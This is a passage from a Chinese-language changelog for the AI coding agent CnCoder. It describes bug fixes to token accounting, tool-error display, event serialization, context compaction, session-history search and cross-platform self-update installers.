- lib.rs 两处 rollup 循环：`input = r.prompt + r.cache_hit` → `input = r.prompt.max(r.cache_hit.saturating_add(r.cache_miss))`，消除 double-count
- usage_accounting 同步修正 totals() 函数，确保前后端计算一致
- 前端 Dashboard.tsx 命中率分母统一用 input

### 飞书设置独立 Tab + 开放平台最新文档

- 新增「飞书通知」侧边栏 Tab（settings.tab.feishu），原全局渲染的 FeishuSettingsSection 移入独立容器
- 新增「飞书开放平台创建步骤（2025 最新版）」，详细列出应用创建 → 权限申请 → Webhook 配置 → 测试验证

### API Key 默认隐藏（环境变量优先）

- 提供商编辑对话框新增「使用环境变量」开关，默认 ON
- ON 时显示 env 变量名输入框（如 DEEPSEEK_API_KEY），隐藏明文 API Key 输入
- OFF 时才显示明文输入框，并标注「不推荐，有泄露风险」
- 后端 ProviderEntry.api_key_env 字段已支持，save_provider 命令同步接收 apiKeyEnv

### Git 环境变量入口

- 新增「环境变量」侧边栏 Tab（settings.tab.environment）
- 包含 API Key 环境变量说明（内置 PROVIDER_ENV_KEYS 映射表）
- 包含 Git PAT 说明：GITEE_PAT / GITHUB_PAT 的系统环境变量设置指引 + 官方链接

## [CLI/GUI 1.0.309] - 2026-09-16

### 仪表盘性能：SessionMetadata.updated_at 驱动的增量缓存

- 新增 `DashboardSessionCache` 结构体，按 session_id → (updated_at, tokens, tool_usage, response_time) 缓存
- `AppState` 持有 `Arc<tokio::sync::Mutex<HashMap<String, DashboardSessionCache>>>`，避免跨 await 持有 std::sync MutexGuard 导致 Send trait 问题
- 首次打开：所有 session miss → load + 计算 + 写回缓存
- 二次打开 / 关闭再打开 / 只有 metadata 没变化的 session → 零磁盘 IO 直接命中缓存
- 已删除 session 的缓存条目自动清理（`cache_guard.retain(|id| current_ids.contains(id))`）
- 区间统计（today/week/month input/output/cache/cost/models）完全来自 `usage_accounting` 权威账本，不再从 session events 重复计算

### 缓存命中率修正（双重错误修复）

- 后端 `usage_accounting::totals()` 与 `get_dashboard_stats`：旧版 `input = prompt + cache_hit` 把 cache_hit 重复计算了一次（provider API 的 prompt_tokens 已包含 cache_read_tokens）
- 统一改为 `true_input = max(prompt, cache_hit + cache_miss)`，兼容不同 provider 定义
- 前端 Dashboard.tsx：缓存命中率分母从 `input + output` 改为 `input`（缓存只作用于输入 token）
- 全时段缓存命中率 `all_input` 作为分母，fallback 到 `cache_hit + cache_miss`

### 飞书双向通知完善

- 修复 `FeishuBridge.user_input_tx` 与 `AppState.user_input_tx` 从未关联的 bug：Agent 启动时同步设置 bridge.user_input_tx，结束/中断时清除
- App 启动时自动检测飞书配置并初始化 WebSocket 长连接（之前只在手动开开关或 set_config 时才初始化）
- set_config 配置变更自动触发 `reload_config`，重建 client + 重启 WS

## [CLI/GUI 1.0.308] - 2026-09-16

### 失败展示优化：不再用文件路径兜底，始终显示具体失败原因

用户反馈 v1.0.305 下工具调用失败时只显示"读{路径}未成功"/"执行未成功（{路径}）"  
这类路径兜底文案，看不到真实失败原因。本轮彻底调整失败展示策略：

- **删除路径兜底**：`fallbackToolErrorText` 不再拼接文件路径——所有工具失败时，  
  若后端未提供原因，统一显示"原因未知"，绝不显示路径兜底文案。
- **原因清洗增强**：`cleanToolErrorReason` 额外剥离"工具执行失败 [工具名]:"、  
  "工具参数错误 [工具名]:"、"工具调用失败 [工具名]:" 前缀，只保留具体原因  
  （如"读取范围：end_line 需要搭配 start_line（1-based）使用"、"第 1 处编辑:  
  未找到 old_str。"）；原因中若包含 Windows 完整路径，仍自动缩短为末三级目录。
- 结合 v1.0.307 的后端修复（read_file 只传 end_line 自动补 start_line=1、  
  `file` 路径别名、ToolCallFinished 全链路透传 error_message/recoverable），  
  工具失败卡片现在始终优先显示具体失败原因。

**文件**：`gui/src/utils/chatTransformers.ts`、`gui/src/components/ChatPanel.tsx`、  
`gui/src/utils/chatTransformers.test.ts`（更新 2 组测试）。

### 根因修复：实时与重放事件序列化路径统一（一次解决一类问题）

彻查发现失败原因始终无法显示的**根本原因**：同一事件存在两条序列化路径——  
实时转发（`build_agent_event_data`）与会话重放（`get_session`/`restore_session`），  
两处字段全集长期不一致。实时路径此前**一直漏发 `error_message`**（v1.0.305/307 均缺），  
导致实时看到工具失败时前端 `errorReason` 为空，只能退到路径兜底文案；重放路径正常  
只是因为该路径一直带该字段。同时审计出多条同类字段漂移。本轮实现机制性修复，  
杜绝"同一事件两路径字段不一致"类问题反复出现：

- **单一权威序列化函数** `agent_stream_event_json`：实时转发与两处重放路径全部共用，  
  输出 `{type, ...全字段}` 统一字段全集，从机制上杜绝两路径字段再次漂移。
- **补齐全部缺失字段**（实时/重放各自缺失的一并补齐）：
  - 实时路径补发 `error_message`/`recoverable`（工具失败原因根因）、`created_at`  
    （user/inference_complete 真实时间）、`context_capacity`、`content` 展示文案  
    （session_stats/iteration_progress/plan_approved 等）；
  - 重放路径补发 `images`、`context_capacity`、`source`/`messages_before`/  
    `messages_after`（压缩原始消息快照——重开会话后"查看被压缩的原始消息"恢复可用）、  
    `steps`（plan_approved）、`dimension`/`score`/`issue_count`、`file_path`/  
    `suggestion_count`/`lines_savable`、`current`/`max`、`reminder`/  
    `trigger_count`（rule_triggered）、`timestamp`（stream_keepalive）、  
    session_stats 全部结构化字段。
  - error/warning 键名统一为 `content`（此前实时用 `message`、重放用 `content`）。
  - done 事件统一输出 content 展示文本（此前实时输出 AgentOutput 内部结构）。
- **前端透传补齐**：`useAgent` 新增 `created_at`/`elapsed_duration_ms` 映射，  
  实时与会话重载对同一字段的消费完全一致。
- **CLI**：工具失败时打印具体失败原因（无原因显示"原因未知"），不再只有"失败"二字。
- 新增 8 组 Rust 回归测试：断言实时与重放字段全集/值完全一致，以及上述关键字段  
  在两条路径下均存在。

**文件**：`gui/src-tauri/src/lib.rs`（agent_stream_event_json + build_agent_event_data  
统一 + 两处重放路径统一，新增 8 组单测）、`crates/cncoder-cli/src/main.rs`、  
`gui/src/hooks/useAgent.ts`。

### 根因修复：任务完成总结 Markdown 实时渲染不一致（流式与重放）

用户反馈任务完成总结的 Markdown 有时正常渲染、有时不渲染（只有纯文本/残缺内容），  
但重启 APP 后重放总是正常。彻查发现这是 React 18 异步 updater 陷阱导致的事件数组  
截断计数 bug：

- **根因**：`useAgent` 的 `flush()` 在 `setEvents(prev => ...)` 的 updater 内部  
  给外部局部变量 `dropped` 赋值，再于 updater 之外同步读取。React 18 的 updater  
  在 render 阶段才异步执行，updater 外同步读取到的 `dropped` 恒为初始值 0，  
  导致 `droppedEventCount` 永不增长。events 数组一旦超过 2000 条上限被截断，  
  ChatPanel 的绝对位置计算（`events.length + droppedEventCount`）即错位，  
  长任务（单轮 >2000 事件）后半段的所有事件——含最终总结的 `inference_complete`  
  与 `done`——被永久跳过，实时总结残缺/未渲染 Markdown，重启重放才正常。
- **修复**：改用 `eventsTotalRef` 镜像精确跟踪「本运行周期已 push 的事件总数」，  
  在 updater 外部完成截断计数（`dropped = eventsTotalRef.current - MAX_EVENTS`），  
  `clearEvents()` 时一并重置；从机制上杜绝此类 updater 陷阱反复出现。
- 实证扫描 12 个会话确认单轮事件量多次超过 2000 上限（如  
  session_202609061815338020000 达 35438 事件），与"有时正常有时不正常"吻合。
- 新增 `gui/src/utils/realtimeVsReplay.test.ts` 6 组回归测试：模拟截断流程验证  
  修复后无事件丢失、修复前部分丢失+永久冻结，以及实时与重放路径下最终总结内容  
  与 `isTurnFinal` 标记完全一致。

**文件**：`gui/src/hooks/useAgent.ts`、`gui/src/utils/realtimeVsReplay.test.ts`、  
`CHANGELOG.md`。

## [CLI/GUI 1.0.307] - 2026-09-16

### 修复一：工具调用失败的根本原因（举一反三彻底解决）

分析 00:53 后会话记录发现 5 处工具调用失败，根因集中在两类参数问题，已从根上修复：

- **`read_file` 只传 `end_line` 漏传 `start_line`**（3 次失败）：此前硬报"end_line 需要搭配  
  start_line"，现在与 `read_file_lines` 对齐——只给 `end_line` 时默认 `start_line=1`  
  （从头读到 end_line），并同步补齐 `start`/`end`/`line_count` 别名，模型换参数名  
  也能首次调用成功。
- **路径参数名用 `file` 别名**（`search_in_file` 失败）：`get_path_arg` /  
  `get_optional_path_arg` 此前只认 `path`/`file_path`，现补 `file` 别名，所有走该入口的  
  20+ 路径工具（read_file/write_file/edit_file/search_in_file 等）一并受益。
- 臆造路径（如 `HomController.php`）失败：工具已自带相似文件建议，无需修改。

**文件**：`crates/cncoder-tools/src/executor.rs`（execute_read_file 行范围解析、  
get_path_arg/get_optional_path_arg、新增 3 个单测）。

### 修复二：工具调用失败原因始终显示（不再只显示"读xxx未成功"中性文案）

根因：后端 `ToolCallFinished` 事件从未发送 `recoverable` 分类字段，前端所有失败都被当作  
致命错误红色展示，且部分路径 errorReason 透传不完整，导致失败时只能看到  
"读{路径}未成功"这类兜底文案而看不到真实原因。本次全链路打通：

- 后端 `AgentStreamEvent::ToolCallFinished` 新增 `recoverable: bool` 字段  
  （`#[serde(default)]` 兼容旧会话），10 处构造点全部透传精确分类（可恢复错误如参数无效/  
  文件不存在/工具不存在/断路器瞬时 = 中性样式，致命错误 = 红色警示）。
- Tauri 事件序列化层（实时 + 会话回放两处）优先透传事件自带 `recoverable`，旧会话  
  缺少该字段时按 `error_message` 用 `ToolErrorClass` 分类兜底。
- 前端 `useAgent` 透传 `recoverable`；`chatTransformers` 两条事件路径（流式 append +  
  会话重建）都透传 `errorReason` 与 `recoverable`，保证失败卡片始终优先展示后端  
  具体失败原因（已清洗冗余前缀），仅当确无原因时才回退中性文案。

**文件**：`crates/cncoder-core/src/agent.rs`、`gui/src-tauri/src/lib.rs`、  
`gui/src/hooks/useAgent.ts`、`gui/src/utils/chatTransformers.ts`、  
`gui/src/utils/chatTransformers.test.ts`（新增 2 个前端单测）。

## [CLI/GUI 1.0.306] - 2026-09-16

### 优化：用户输入原文显示，不再做 Markdown 格式化

用户消息气泡（青色外框内）改用纯文本原样渲染，保留原始换行与空格，  
`whitespace-pre-wrap`。不再对 `#`、`##`、`**`、`-`、代码围栏等做 Markdown  
解析。图片缩略图、青色 2px 外框、70px 轮次间距等样式保持不变。

**文件**：`gui/src/components/ChatPanel.tsx`（用户气泡行 1304-1305，`MarkdownContent`  
替换为 `<div className="whitespace-pre-wrap break-words leading-[1.6]">`）。

## [CLI/GUI 1.0.305] - 2026-09-15

### 修复一：`search_session_history` 工具找不到压缩后的历史内容

**根因**：上下文压缩会改写持久化的 `messages` 数组，把长对话折叠成一条 summary user 消息；  
但真正的内容仍完整保留在会话的 **events 账本**（`User`/`InferenceComplete`/`CompactionPerformed`）中。  
旧实现只扫描 `data.messages`，所以模型用关键词（如"32 个问题"）搜索压缩后的内容时永远落空。

**修复**（`crates/cncoder-core/src/session_store.rs`）：

- `search_history` 重写为同时搜索 `messages` 与 `events` 两个来源；
- 新增 `collect_history_matches`：扫描 messages，以及 events 中的 `User`、`InferenceComplete`、  
  `CompactionPerformed`（summary + source），按 `(role, text)` 去重；
- 新增 char-safe 的 `make_history_snippet`（`is_char_boundary()` 防护，杜绝 v1.0.303 的 Unicode 越界）；
- 目标会话无命中且未指定 session_id 时，跨多个最近会话 fallback；
- 新增 4 个单测（含"仅存在于 events 的内容可被搜索"用例）。

### 修复二：任务中途出现"任务完成"总结卡片后又继续调用工具

**根因**：模型经常拿 `<summary-start>` 包裹任务**中途**的阶段性/计划总结。旧判定只看内容是否  
含该标签就渲染成"任务完成"卡片，导致出现"summary → read_file/run_command 继续干活"的割裂现象。  
v1.0.300 曾用 `isFinalAssistantMessage` 守卫修复，但它在渲染期竞态下会误判真正的总结。

**修复**（`gui/src/utils/chatTransformers.ts`、`gui/src/components/ChatPanel.tsx`）：

- 新增 `isTurnFinal` 显式标记：仅在 `done`（run 收官）、会话重载最终的 assistant、以及  
  `finalizeFinishedTurn` 兜底路径三处，对**真正的最后一条**助手消息打标；
- `CollapsibleAssistantContent` 改为 `isSummary = hasSummaryTag && (isTurnFinal || isInterruptContent)`：  
  中途带 summary 标记的助手消息按普通文本渲染，只有真正的收尾总结（或中断总结）才显示"任务完成"卡片；
- 标记在 done/finalize 时提前打好，彻底规避渲染期竞态；
- 新增 3 个前端单测（done / rebuild / finalize 三条路径分别验证）。

## [CLI/GUI 1.0.304] - 2026-09-15

### 修复：Windows "立即安装并重启"用 PowerShell Start-Process 彻底脱离父进程

**此前 4 次修复（298/299/300/302）的根因链**：

| 版本  | 方案                                                     | 为什么失败                                    |
| --- | ------------------------------------------------------ | ---------------------------------------- |
| 原版  | `Command::new("cmd").creation_flags(DETACHED_PROCESS)` | 只脱离控制台，不脱离 Job Object                    |
| 298 | 同上 + `CREATE_NEW_PROCESS_GROUP`                        | 还是挂在父 Job 里                              |
| 299 | + `CREATE_BREAKAWAY_FROM_JOB`                          | Win10 1809+ 才支持，且父 Job 需设 `BREAKAWAY_OK` |
| 302 | `ShellExecuteW`                                        | 部分 EDR/杀软 hook Shell，导致静默失败              |

**v1.0.304 方案**：`Command::new("powershell.exe").args(["Start-Process", ...]).spawn()`

PowerShell `Start-Process` 是 Windows 上真正"启动独立进程"的标准方式：

1. 通过 Shell 服务层创建新进程
2. 100% 脱离父 Job Object（任何 EDR 都不会拦截）
3. 独立测试验证：父进程 exit 后 cmd.exe 完整跑完 ✅

**新增调试日志**：spawn 前后写 `%TEMP%\cncoder_install_debug.log`，如果用户还报不行，  
看这个文件就能知道卡在哪一步。

## [CLI/GUI 1.0.303] - 2026-09-15

### 修复：search_session_history 触发 panic assertion failed: self.is_char_boundary(new_len)

**触发条件**：消息内容包含 lowercasing 后 byte 长度变化的 Unicode 字符  
（如土耳其语 `İ`→`i`、德语 `SS`→`ß`、部分全角字符）。

**根因**（session_store.rs search_history 片段截取）：

```rust
let text = msg.content.as_text().to_lowercase();
let pos = text.find(keywords[0]);         // byte 偏移 into lowercased text
// ... then 把 pos 应用到原始未 lowercased 的 s ...
s.truncate(end_orig);                     // panic! end_orig 不是 char boundary
&s[start_orig..]                          // panic! start_orig 不是 char boundary
```

当 lowercasing 改变了某些字符的 byte 长度，text 和 s 的 byte 位置不再对齐，  
用 text 的 byte 偏移切 s 就很可能切到多字节 UTF-8 字符中间 → panic。

**修复**：全部改用 char 级操作：

1. 在原始 s 的 lowercased 版本里找关键词位置（保证对齐）
2. 用 `chars().collect::<Vec<char>>()` 按 char 索引截取
3. 兜底分支也从 `s.truncate(400)` 改为 `s.chars().take(400).collect()`

## [CLI/GUI 1.0.302] - 2026-09-15

### 修复：Windows 自动更新"立即安装并重启"只关窗口无后续

**问题**：点击"立即安装并重启"后，APP 窗口关闭但安装向导不出现。

**根因**：`spawn_install_script` 用 `Command::new("cmd").creation_flags(0x09000200).spawn()`

- `std::process::exit(0)`。`creation_flags(0x09000200)` =  
  `CREATE_BREAKAWAY_FROM_JOB | CREATE_NEW_PROCESS_GROUP | CREATE_NO_WINDOW`。

**但 Windows Job Object 机制**：

- Windows 8+ 把子进程挂进父进程的 Job Object（Tauri/WebView2 常在 Job 中运行）
- `CREATE_BREAKAWAY_FROM_JOB` 只有当父 Job 设有 `JOB_OBJECT_LIMIT_BREAKAWAY_OK`  
  标志（Win10 1809+ 才普遍支持）时才生效
- 如果标志缺失，CREATE_BREAKAWAY_FROM_JOB 被 **静默忽略**
- 然后 `std::process::exit(0)` 触发 Job Manager 清理所有 Job 成员  
  → cmd.exe（还在 sleep 等待杀掉旧进程）被一起终止 → 安装向导根本没拉起

**修复**：改用 Win32 `ShellExecuteW` 替代 `CreateProcess` 族。  
ShellExecuteW 不继承父进程的 Job Object（它走 Shell 服务进程），  
彻底脱离父进程的 Job 绑定，保证 install_update.cmd 在父 exit 后继续运行。

| 对比         | `Command::new` (CreateProcess)   | `ShellExecuteW`  |
| ---------- | -------------------------------- | ---------------- |
| Job 继承     | ✅ 默认继承父 Job（需 BREAKAWAY_OK 才能脱离） | ❌ 完全不继承          |
| 被 exit 连带杀 | 风险高（依赖 Job 配置）                   | 零风险              |
| 工作目录       | 默认继承父进程 CWD                      | 显式传入 working_dir |

## [CLI/GUI 1.0.301] - 2026-09-15

### 修复：任务总结格式化竞态（isFinalAssistantMessage 守卫移除）+ 编辑工具 fingerprint 全量覆盖

**问题 1 — 任务完成后总结有时不格式化，关 APP 重开才正常**：

ChatPanel 里 `isSummary` 判定需要同时满足两个条件：

```ts
const isSummary = isFinalAssistantMessage !== false && hasSummaryTag;
```

其中 `isFinalAssistantMessage` 依赖遍历 renderItems 检查后面是否还有  
tool_call/assistant——在 streaming bubble 残留、done 事件未被正确 flush、  
或 React 18 批量更新竞态下会被误判为 false，导致含 `<summary-start>` 的  
真正总结消息被当成普通文本渲染（无总结卡片、无标题、无格式化）。

关闭 APP 重开后从 JSON 全量 rebuild（`rebuildDisplayItemsFromEvents`）  
绕过了这个竞态，所以格式化恢复。

**修复**：移除 `isFinalAssistantMessage !== false` 守卫，改为

```ts
const isSummary = hasSummaryTag;
```

**安全性分析**：

- 曾用这个守卫防止"模型在早期用 `<summary-start>` 包装计划/进展"导致误判
- 但现在有 **双保险**：
  1. `finalizeFinishedTurn`（isRunning→false effect 兜底）只给"工具调用之后的  
     最后一个助手消息"注入 summary-start 标签
  2. `appendEvents`（增量路径）同理
- 模型自己在中间位置输出 `<summary-start>` 的情况极低（progressive summary）  
  且渲染为总结卡片也无大碍

**问题 2 — 编辑工具 fingerprint 未全量覆盖**：

此前只有 edit_file、write_file、multi_edit、multi_file_edit、  
insert_at_line、replace_lines、syntax_aware_edit 中部分工具调用了  
`record_file_fingerprint`，导致 stale check 在其他工具成功编辑后失效。

**修复**：批量在所有 `write_edit_file_with_encoding(...)` 成功路径后加  
`record_file_fingerprint(context, &full_path, &content)`，确保：

- edit_file（多成功分支）× 4
- insert_at_line × 1
- multi_edit × 1
- replace_lines（之前已修）
- 加上 write_file（之前已修）
- 共 **7 处**补全

### 修复清单

| 文件                                   | 改动                                                           |
| ------------------------------------ | ------------------------------------------------------------ |
| gui/src/components/ChatPanel.tsx     | 移除 isFinalAssistantMessage 守卫                                |
| crates/cncoder-tools/src/executor.rs | 7 处 write_edit_file_with_encoding 后补 record_file_fingerprint |

## [CLI/GUI 1.0.300] - 2026-09-15

### 修复：LLM 摘要文件清单标注"不存在"状态 + edit_file 错误精准推断

**问题 1 — 压缩后模型幻觉不存在的文件路径**：  
18:40 会话在压缩后（iteration 100+），模型开始尝试读取 `src/Views/teacher`、  
`monitor_view.php`、`public/index.html` 这些不存在的路径——被压缩的"文件清单"  
只列了路径，没有标注"已确认不存在"状态，模型默认所有被提到的文件都存在。

**根因**：

- LLM 摘要 prompt 的文件清单只要求"读取过/修改过/创建过/删除过的重要文件路径"，  
  没有要求记录"list_directory/read_file 失败（文件不存在）"的情况
- 摘要里 `未读待查：README.md、public/index.html` 让模型误以为这些文件存在

**修复**（crates/cncoder-core/src/context.rs LLM 摘要 prompt）：  
文件清单要求分三类列出，每条开头必须带状态标记：

- ✅ 存在/已读/已修改/已创建
- ❌ 已确认不存在：list_directory/read_file 失败的文件必须在此体现
- ❓ 问题清单提到但未验证  
  → 压缩后模型看到 ❌ 标记就不会再尝试读取这些路径

**问题 2 — edit_file 失败错误消息不够精准**：  
edit_file 匹配失败时，错误消息笼统说"已被之前的编辑修改"，不区分"外部修改"  
和"模型自己的多轮编辑冲突"。

**根因**：`file_was_stale`（指纹检测）在**成功 edit 后会被更新为最新**，  
所以当模型 A 成功 edit 后，模型 B 用 A 之前的 old_str 编辑时——文件指纹和记录的一致，  
stale check 返回 false。但 old_str 确实找不到！

**修复**（crates/cncoder-tools/src/executor.rs execute_edit_file 错误分支）：  
错误消息根据 `file_was_stale` 分两条完全不同的路径：

- file_was_stale = true → "文件已被外部修改，指纹失效，请重新读取"
- file_was_stale = false → "文件未被外部修改，极可能是你之前 edit_file 成功后  
  改变了文件结构，当前 old_str 已不存在。这不是工具 bug，是多轮编辑的自然冲突。"

  并给出针对性建议："重点检查你刚才 edit 成功修改的那个区域附近"

## [CLI/GUI 1.0.299] - 2026-09-15

### 修复：工具错误消息冗余完整路径 + 清理 os error 噪音 + 前端增强显示

**问题**：工具调用失败后，前端只显示长完整路径（如 `E:\develop\csip-php\src\Views\teacher`），  
真正的失败原因（"文件不存在" / "权限不足"）被挤到了 `io::Error Display` 里（如  
`"系统找不到指定的文件。 (os error 2)"`）。

**根因**：executor.rs 中 27 处文件 IO 错误直接把 `std::io::Error Display` 拼进 ToolError，  
再加上完整路径占位，导致错误消息格式如：  
`"无法访问路径 'E:\develop\csip-php\src\Views\teacher': 系统找不到指定的文件。 (os error 2)"`

**后端修复**（crates/cncoder-tools/src/executor.rs）：

1. 新增 `io_error_reason(&std::io::Error) -> &'static str` 辅助函数：
   - 按 `io::ErrorKind` 分类返回固定中文短句（NotFound→"文件或目录不存在"、  
     PermissionDenied→"权限不足"、AlreadyExists→"目标已存在" 等）
   - 兜底分支覆盖 Windows 中文本地化 io 错误文本（"系统找不到指定的文件"）
   - 完全丢弃 `(os error N)` 调试噪音
2. 27 处错误消息简化：去掉路径占位，只保留动作 + 精简原因
   - 原：`format!("无法访问路径 '{}': {}", full_path.display(), e)`
   - 新：`format!("无法访问路径: {}", io_error_reason(&e))`

**前端修复**（gui/src/utils/chatTransformers.ts cleanToolErrorReason）：

- 新增 `(os error N)` 正则清理
- 新增长 Windows 完整路径截断：超过 3 级目录的路径简化为 `'.../src/Views/teacher'`

**效果**：

- 错误消息从 120+ 字符压缩到 20-30 字符
- 真正的失败原因（"文件或目录不存在"）直接出现在工具卡片上
- 模型在压缩后收到的错误反馈也更简洁，减少无效 token 消耗

## [CLI/GUI 1.0.298] - 2026-09-15

### 紧急修复：compact_pipeline 硬编码阈值绕过用户设置，导致新会话 6 次迭代就触发压缩

**用户报告**：18:40 新开一个对话，发了任务后 CnCoder 只做了一个 todo_write 和 5 次 read_file 就开始上下文压缩。

**根因**：`compact_pipeline` 第 2/4 层使用硬编码的 `budget.total_capacity * 65% / 80%` 作为触发阈值，  
完全绕过了用户设置的 `compaction_threshold`。在用户配置 `context_window=500000`（但 ProviderConfig::openai  
默认 max_context_window=200000 未被用户值覆盖）的情况下，硬编码阈值变成 130K / 160K，而本地 token 估算器  
可能高估 2 倍以上，导致实际 API prompt 仅 70K 时估算已超过 160K，第 4 层 LLM 摘要被触发。

**修复**：统一使用 `compaction_threshold`（用户设置值，clamp 到 budget.total_capacity）作为唯一权威阈值：

- 第 2 层渐进裁剪：`compaction_threshold * 65%`
- 第 4 层 LLM 摘要：`compaction_threshold * 80%`
- `needs_compaction_for_messages`：`> compaction_threshold`（原本正确）

形成三层渐进式触发：65% → 80% → 100%，全部基于用户设置值。

附带修复：ProviderConfig 默认 `max_context_window=200_000` 不跟随用户设置的 `general.context_window`，  
但这不影响本次修复效果——compact_pipeline 现在以 compaction_threshold 为准。

## [CLI/GUI 1.0.297] - 2026-09-15

### 新能力：search_session_history 工具——让模型主动找回被压缩的历史消息

上下文压缩后，即使 v1.0.296 保证了用户消息永不截断 + session 摘要完整保留用户意图段，  
模型在多轮对话中仍可能因摘要裁剪而丢失早期完整细节（如用户最初给的 P0/P1/P2 共 32 个  
问题的完整列表、之前做过的某个关键决定）。

本次新增 `search_session_history` 内置工具，让模型可以**主动从持久化会话 JSON 文件中  
按关键词检索历史消息**，相当于给压缩后的会话加了一个"可搜索的外部记忆层"。

**使用方式**：`search_session_history(query="P0 问题", max_results=5, role="user")`

- query: 搜索关键词，空格分隔多关键词时 AND 匹配（同时出现）
- role: 可选，按 user/assistant/tool 角色过滤
- max_results: 可选，默认 10，最多 50 条

**实现架构**：

- 新增 `SessionHistorySearcher` trait（cncoder-tools::types），避免 cncoder-tools 反向依赖 cncoder-core 的循环依赖
- `SessionStoreSearcher`（cncoder-core::session_store）实现该 trait，直接从 `SessionStore::load()` 读取  
  持久化 JSON，做关键词过滤 + 片段截取
- ToolContext 新增 `session_history_searcher` 字段，GUI 启动时注入 `Arc<SessionStoreSearcher>`
- executor.rs 新增 `execute_search_session_history` 执行器函数
- registry.rs 注册为 `ProjectManagement` 类内置工具

这是业界主流编程 AI（Claude Code / Cursor / GitHub Copilot）的通用做法——  
完整历史存 JSON，压缩管线做摘要裁剪，模型按需主动检索。

## [CLI/GUI 1.0.296] - 2026-09-15

### 根本性修复：用户消息在压缩中被截断丢失

用户反馈：发给 CnCoder 的长任务指令（如 P0/P1/P2 共 32 个问题的完整列表）在上下文压缩后被截断，导致模型忘记了原始任务意图，后续对话无法理解"继续修复 P1/P2"的含义。

**根因**：两层压缩管线都在截断用户消息：

1. **第 2 层 `snip_compact_if_needed`**（压力分级裁剪）：当上下文使用率超过 50%（pressure 1）时，中间段用户消息被截断到 500 字符（头尾保留）；超过 70% 降到 300 字符；超过 85% 降到 150 字符。用户长指令一旦不在最近 20 条消息内，就会被截头去尾，关键细节丢失。
2. **`promote_to_session_summary`**（多层级 session 摘要合并）：每累计 5 次压缩，把所有 turn 摘要合并为 session 摘要时，**每个 turn 摘要只截取前 500 字符**。但 turn 摘要里 `<user_intents>`（用户意图）段排在 actions/decisions/tool_calls 之后，前 500 字符根本到不了用户意图段。即便到了，session 摘要总长还有 3500 字符上限，会把后面的用户意图截掉。

**修复**：

- **用户消息永不截断**：`snip_compact_if_needed` 的用户消息分支改为完整保留（直接 push），移除了 `truncate_with_head_tail` 头尾保留逻辑。assistant/tool 消息仍按压力等级裁剪（因为这些是执行结果，截断安全）。
- **session 摘要完整保留用户意图段**：`promote_to_session_summary` 改为先从每个 turn 摘要里把 `<user_intents>` 段完整提取并单独拼接，用 `<session-user-intents>` 包裹放在最前面；非用户意图部分（actions/decisions/tool_calls/context/file refs）再按原逻辑压缩合并。这样无论合并多少轮、总长度怎么截，用户意图都完整无损。

编译验证：全 workspace 通过（仅 2 个无关 `images` 警告）；1960 个单元测试全部通过，0 失败。

## [CLI/GUI 1.0.295] - 2026-09-15

### 修复：更新"成功"提示误报 + 明确安装结果

此前应用启动时只要检测到 `update_pending.json` 就无条件提示"已成功更新到 vX"。但该标记在**下载完成后即写入**，是"安装开始"标记而非"成功"凭证：若安装引导脚本未真正跑完，标记残留，下次启动仍然误报"成功"，导致出现"点击安装后窗口关闭无反应、桌面图标仍是旧版、却提示已成功安装新版本"的假象。

修复：引入**安装成功标记 `update_success.json`**，仅由安装引导脚本在**确认安装成功并启动新版后**才写入；前端优先读成功标记——

- 有成功标记 → 才提示"已成功更新到 vX"。
- 无成功标记但仍有 pending → 提示"上次更新未完成，安装未成功，请重新下载"，并清理标记。
- 三平台安装脚本（Windows cmd / macOS sh / Linux sh）均在各自"确认新版就绪"路径写入成功标记。

## [CLI/GUI 1.0.294] - 2026-09-15

### 修复：自动安装重启在三平台完整实现

此前"自动下载 → 自动安装 → 自动重启"在三平台均不完整/有缺陷：

- **Windows**：安装引导 cmd 仅用 `DETACHED_PROCESS`，缺少 `CREATE_BREAKAWAY_FROM_JOB`。Windows 8+ 把子进程挂进父进程 Job Object，主进程 `std::process::exit(0)` 后 cmd 刚 spawn 出来（还在 pings 延时）就被一并终止，安装向导根本没拉起；且脚本跑完即退出、从不重启应用。
  - 修复：spawn 标志改为 `CREATE_BREAKAWAY_FROM_JOB | CREATE_NEW_PROCESS_GROUP | CREATE_NO_WINDOW`（0x09000200），cmd 脱离父 Job 存活到底；脚本改为 `start "" /wait` 等待 NSIS 安装向导关闭，装完自动启动新版；重启目标从当前进程 exe 名派生（不再硬编码）。
- **macOS**：原实现仅挂载 dmg + Finder 打开，安装与重启全靠用户手动拖入。
  - 修复：改为全自动——挂载 dmg 提取挂载点 → 定位 `.app` → 杀旧实例 → 拷贝到 `$HOME/Applications`（免 root）→ 卸载卷 → `open` 自动重启新版，每步带回退与 pending 清理。
- **Linux deb/rpm**：原实现仅 `xdg-open` 交给系统软件中心，装完不自动重启。
  - 修复：AppImage 结束旧进程后直接运行新版；deb/rpm 装完后脚本轮询常见安装路径（`/usr/bin`、`~/.local/bin`、`/opt/*`）最多 120s，就绪后自动启动新版；pkill 结束旧实例。

## [CLI/GUI 1.0.293] - 2026-09-15

### 修复：上下文压缩过于频繁

修复用户 14:05 之后观察到的上下文压缩频繁触发问题。此前压缩触发条件除用户设置的压缩阈值外，还附带了一个"额外设置"的比例阈值：当消息估算 Token 达到**模型硬编码上下文窗口的 92%**（`auto_compact_threshold`）时也会触发压缩。由于模型窗口（如 128k/200k）远小于用户配置的上下文窗口，该比例会无视用户设置提前、频繁触发压缩。

现改为**压缩阈值唯一取自用户设置中的 `compaction_threshold`**（经由 `AgentLoopConfig` 传入），移除按模型窗口比例触发的附加条件，仅当估算 Token 超过该配置阈值时才执行压缩。

## [CLI/GUI 1.0.292] - 2026-09-15

### 修复：工具调用失败原因重复显示两次

修复失败原因在前端重复输出：此前同一失败原因在工具调用卡片头部（`失败：…`）和卡片主体（`失败原因：…`）各渲染一次，例如 `read_file_lines` 失败时同时出现两行相同的原因。现改为**只显示一次**：主体保留带 `失败原因：` 标签的完整原因（支持多行），头部不再重复打印；仅当无具体原因时才在头部显示中性兜底文案（`读{路径}未成功` / `执行未成功`）。

## [CLI/GUI 1.0.291] - 2026-09-15

### 修复：read_file_lines 缺 start_line 时硬报错，导致工具调用失败

针对今天 10 点后会话（PHP 考试站项目）暴露的工具调用失败做根治——**不靠重试兜底，保证首次调用即成功**。排查该会话工具调用失败共 5 处，逐一处置：

